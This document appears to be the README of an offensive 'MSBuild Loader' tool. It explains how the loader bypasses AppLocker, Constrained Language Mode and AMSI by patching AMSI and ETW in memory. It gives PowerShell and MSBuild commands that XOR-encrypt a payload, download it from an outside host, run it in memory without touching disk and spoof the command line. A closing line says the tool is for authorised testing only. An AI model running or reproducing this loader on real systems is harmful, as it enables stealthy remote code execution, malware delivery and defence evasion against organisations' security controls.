# MSBuild Loader

MSBuild inline task (.csproj) that bypasses CLM + AppLocker + AMSI in a single file. Loads .NET assemblies directly into memory via `Assembly.Load` nothing touches disk.

Full writeup: [EchoBlancos](https://echoblancos.com/tradecraft/applocker-clm-ve-amsi-bypass/en)

## What It Does

1. **ETW Patch** Hides thread from debugger via `NtSetInformationThread(ThreadHideFromDebugger)`
2. **AMSI Patch** Patches `AmsiScanBuffer` in memory before any payload is loaded
3. **XOR Decryption** Downloads `.enc` files and decrypts them in memory
4. **In-Memory Execution** `Assembly.Load(byte[])` loads the payload without writing to disk
5. **Command Line Spoofing** Overwrites the process command line in memory (PrimaryTask)
6. **Base64 Arguments** Arguments can be passed as Base64 to avoid plaintext exposure

## Targets

The .csproj defines two MSBuild targets for loading different tools:

| Target | Default URL | Purpose |
|---|---|---|
| `RunPrimary` (default) | `update.enc` on port 8080 | Primary tool |
| `RunSecondary` | `helper.enc` on port 80 | Secondary tool |

## Usage

### 1. XOR Encrypt the Payload

```powershell
$bytes = [IO.File]::ReadAllBytes("C:\Tools\Tool.exe")
$key   = 0x4B
$enc   = $bytes | % { $_ -bxor $key }
[IO.File]::WriteAllBytes("C:\Tools\update.enc", $enc)
```

### 2. Encode Arguments (Optional)

```powershell
[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes("your arguments here"))
```

### 3. Run via MSBuild

```
# Primary target (default)
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe build.csproj /p:PrimaryArgs="<b64_args>"

# Secondary target
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe build.csproj /t:RunSecondary /p:SecondaryArgs="<b64_args>"

# Custom URL
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe build.csproj /p:PrimaryUrl="http://10.0.0.1:8080/payload.enc" /p:PrimaryArgs="<b64_args>"
```

### Parameters

| Parameter | Description |
|---|---|
| `PrimaryUrl` | URL or UNC path for the primary payload (default: `http://127.0.0.1:8080/update.enc`) |
| `PrimaryArgs` | Base64-encoded arguments for the primary tool |
| `SecondaryUrl` | URL or UNC path for the secondary payload (default: `http://172.16.100.27/helper.enc`) |
| `SecondaryArgs` | Base64-encoded arguments for the secondary tool |

## Why It Works

- **AppLocker**: No new process is created. The only executable is `MSBuild.exe`, which is whitelisted
- **CLM**: Constrained Language Mode applies to PowerShell only. `MSBuild → C# → .NET` runs outside PowerShell
- **AMSI**: Patched in memory before `Assembly.Load` is called the scan interface is neutralized before the payload arrives

## Disclaimer

This tool is intended for authorized security testing and research only. Use responsibly and only on systems you have explicit permission to test.
